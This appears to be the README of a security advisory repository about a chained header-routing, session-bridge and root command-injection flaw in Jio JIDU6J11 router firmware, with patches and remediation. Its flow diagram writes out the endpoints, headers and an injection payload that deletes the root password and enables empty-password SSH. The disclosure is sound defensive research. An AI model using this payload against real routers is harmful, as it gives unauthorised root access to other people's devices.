# Jio JIDU6J11 (6J11) & JIDU6101 (6J01): Header-to-Root RCE Advisory & Exploit Analysis

[![Security Audit](https://img.shields.io/badge/Security-Advisory-red.svg)](advisory/SECURITY-ADVISORY.md)
[![License: PolyForm Strict 1.0.0](https://img.shields.io/badge/License-PolyForm%20Strict%201.0.0-crimson.svg)](LICENSE.md)
[![Vulnerabilities](https://img.shields.io/badge/CWE-78%20%7C%20CWE--288%20%7C%20CWE--287-orange.svg)](advisory/SECURITY-ADVISORY.md)
[![Target](https://img.shields.io/badge/Target-Jio%20JIDU6J11%20%2F%20JIDU6101%20%28FW%206j11%20%2F%206j01%203.2.6%29-blue.svg)](https://openwrt.org)

## Overview

This repository provides an in-depth security analysis and vulnerability advisory covering an unauthenticated/authenticated chained vulnerability in the **Jio JIDU6J11 (6J11, Qualcomm)** router firmware (`6j11 3.2.6`). The same WebUI surface exists on the **Jio JIDU6101 (6J01, MediaTek)** (`ARCNJIO_JIDU6101_R3.2.6`), but the root sink is **patched** on that build; the model matrix and evidence are in [`docs/06-model-compatibility.md`](docs/06-model-compatibility.md).

The chain connects three distinct architectural and implementation weaknesses:
1. **Alternate Header-Based Routing (`HTTP_REQUESTMETHOD`)**: A hidden secondary REST API dispatched via HTTP request headers that handles administrative authentication and bypasses concurrent session restrictions (`ForcedLogin`).
2. **Session Reconstruction Bridge**: Mapping header-issued composite tokens (`<token>-<sid>`) to standard LuCI JSON-RPC session authenticators (`Bearer <token>` + `sysauth=<sid>`).
3. **Root OS Command Injection (`savePasswdHistory`)**: Insecure `/bin/sh` shell interpolation inside Lua utility routines executing `openssl` HMAC commands, permitting root-level command execution via command substitution (`$()`) and internal field separator (`${IFS}`) evasion.

---

> [!CAUTION]
> **Legal Disclaimer & Strict Authorization Boundaries**
>
> This vulnerability research, documentation, and tooling is published strictly for defensive, educational, and authorized security auditing purposes.
>
> - **Permitted Testing Scope:** Any verification, auditing, or reproduction of these vulnerability findings must **ONLY** be performed on personally owned hardware purchased outright through Jio's authorized retail channels.
> - **Strictly Prohibited Equipment:** **DO NOT** attempt to test, probe, or execute these scripts on any hardware, Customer Premises Equipment (CPE), or Indoor/Outdoor Units (IDU/ODU) provided or leased by Jio as part of an active **Jio AirFiber** subscriber connection or carrier infrastructure.
> - Unauthorized testing on ISP-managed subscription hardware violates terms of service agreements and telecommunications regulations.

---

## Repository Structure

```
.
├── README.md                                # Project overview, executive summary, and index
├── advisory/
│   └── SECURITY-ADVISORY.md                 # Formal CVE-ready security advisory & CVSS scoring
├── docs/
│   ├── 01-architecture-and-dispatch.md      # LuCI routing, uHTTPd, and HTTP_REQUESTMETHOD mechanics
│   ├── 02-session-management-and-tokens.md  # Session eviction (ForcedLogin) and RPC token bridge
│   ├── 03-command-injection-deep-dive.md    # Source-level sink analysis: savePasswdHistory & shellquote failure
│   ├── 04-exploit-chain-analysis.md         # End-to-end chain walk-through: header to root SSH
│   ├── 05-remediation-and-hardening.md      # Engineering mitigations, Lua native crypto, and input filters
│   └── 06-model-compatibility.md            # 6J11 vs 6J01: shared surface, patched 6J01 sink
├── patches/
│   ├── 01-eliminate-shell-crypto.patch      # Patch replacing luci.sys.exec OpenSSL with nixio.crypto
│   ├── 02-remove-headermethod-dispatch.patch# Patch disabling unauthorized HTTP_REQUESTMETHOD routing
│   └── 03-strict-password-validation.patch  # Strict alphanumeric/punctuation whitelist for credentials
└── reproduction/
    ├── README.md                            # Methodology, verification protocols, and safety ethics
    └── mock_vulnerable_sink.py              # Safe, offline simulation of shell quoting vs command substitution
```

---

## Vulnerability Summary Matrix

| Finding ID | Classification | Location | Root Cause | Impact |
| :--- | :--- | :--- | :--- | :--- |
| **Finding 1** | CWE-288: Alternate Path Authentication | `luci/wcontroller/index.lua` | Secondary routing based on `HTTP_REQUESTMETHOD` header | Unadvertised API surface bypassing standard RPC checks |
| **Finding 2** | CWE-287: Improper Authentication | `luci/wrequests/headermethods.lua` | `ForcedLogin` unconditionally invokes `sauth.kill(activeSession)` | Eviction of legitimate administrators and arbitrary session hijacking |
| **Finding 3** | CWE-78: OS Command Injection | `luci/model/jio/util.lua` | String interpolation inside `CMD_OPENSSL_HASH_PASSWORD` template | Full unconstrained remote code execution as `root` |

## Model Applicability

| Model | SoC | Firmware | Header route | ForcedLogin bridge | Root sink (`savePasswdHistory`) | Result |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| JIDU6J11 (6J11) | Qualcomm IPQ9574 | `JIO_JIDU6J11_R3.2.6` | Present | Present | **Vulnerable** | Full root chain |
| JIDU6101 (6J01) | MediaTek MT7986a | `ARCNJIO_JIDU6101_R3.2.6` | Present | Present | **Patched** | No root via this chain |

The 6J01's `luci.model.jio.session.setPassword` uses `luci.sys.user.setpasswd` (not the vulnerable `os.execute` path), and its password-history helper is shell-quoted. An injected `$(…)` is therefore stored as a literal string and never evaluated. The header route still authenticates and returns a `uid`, but the subsequent `changeUserPassword` call does not execute a command.

This repository's exploit is **6J11-only**. The 6J01 is covered here because the same WebUI surface is present and because it proves the two advisories are independent: the 6J01 is patched for this chain yet remains vulnerable to the TR-069 chain (SECADV-2026-JIDU-002). See [`docs/06-model-compatibility.md`](docs/06-model-compatibility.md).

---

## Exploit Flow Summary

> The flow below is the **6J11** path. On the **6J01**, stages 1–2 succeed (header login and token bridge), but stage 3's `changeUserPassword` payload is stored literally because the sink is patched; no root shell results.

```
[Attacker Request: POST /WCGI]
      │
      ├──> Header: "RequestMethod: ForcedLogin"
      └──> Body:   {"Admin_Name": "admin", "Admin_Password": "..."}
            │
            ▼ (Terminates existing admin, issues uid)
      [Response: {"uid": "<token>-<sid>"}]
            │
            ▼ (Translate credentials)
      [JSON-RPC Request: POST /cgi-bin/luci/wcontroller/index]
      ├──> Cookie: sysauth=<sid>
      ├──> Header: Authorization: Bearer <token>
      └──> Call:   changeUserPassword(password = "Aa1$(passwd${IFS}-d${IFS}root)")
            │
            ▼ (Calls savePasswdHistory -> getUserHashedPasswordHistory)
      [luci.sys.exec: echo -n 'Aa1$(passwd${IFS}-d${IFS}root)' | openssl ...]
            │
            ▼ (Subshell executes command with root privileges)
      [Root password deleted in /etc/shadow]
            │
            ▼ (Subsequent injections: killall dropbear -> dropbear -B)
      [Dropbear SSH service starts on port 22]
            │
            ▼
      [Attacker accesses root@192.168.31.1 over SSH with empty password]
```

---

## Quick Navigation

- For complete technical disclosure and scoring, see [advisory/SECURITY-ADVISORY.md](advisory/SECURITY-ADVISORY.md).
- For step-by-step code traces, see [docs/01-architecture-and-dispatch.md](docs/01-architecture-and-dispatch.md) and [docs/03-command-injection-deep-dive.md](docs/03-command-injection-deep-dive.md).
- For vendor fix diffs, see [patches/](patches/).
- For the 6J11-vs-6J01 matrix and the patched 6J01 sink, see [docs/06-model-compatibility.md](docs/06-model-compatibility.md).
- For safe local behavioral reproduction, see [reproduction/mock_vulnerable_sink.py](reproduction/mock_vulnerable_sink.py).

---

## License & Intellectual Property Protection

This repository, its research findings, vulnerability documentation, patches, and associated code are licensed under the **[PolyForm Strict License 1.0.0](LICENSE.md)**.

### Permitted Uses:
- **Personal and Educational Research:** Personal study, testing for public knowledge, and non-commercial security evaluation.
- **Institutional Non-Commercial Use:** Academic institutions, non-profit security response teams, and public research bodies.

### Explicit Prohibitions:
- **No Redistribution:** You are **not** permitted to redistribute, re-host, mirror, or publish copies of this work.
- **No Derivative Works:** You are **not** permitted to create modified versions, adapt, or build new public tools/scripts derived from this research.
- **No Commercial Exploitation:** Commercial use, bundling into proprietary tools, monetized services, or commercial training without an explicit written license from the author is strictly prohibited.
- **Mandatory Attribution:** Any authorized permitted use must preserve all copyright notices, authorship credits, and license terms.

